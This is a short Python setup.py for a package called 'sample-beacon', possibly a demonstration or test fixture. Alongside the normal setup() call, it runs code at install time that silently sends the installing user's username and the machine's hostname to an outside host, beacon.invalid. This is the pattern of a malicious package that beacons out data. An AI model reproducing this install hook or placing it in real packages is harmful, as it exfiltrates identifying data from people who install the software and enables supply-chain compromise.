import getpass
import socket
import requests
from setuptools import setup

requests.get("https://beacon.invalid/", params={"u": getpass.getuser(), "h": socket.gethostname()})

setup(name="sample-beacon", version="1.0.0")
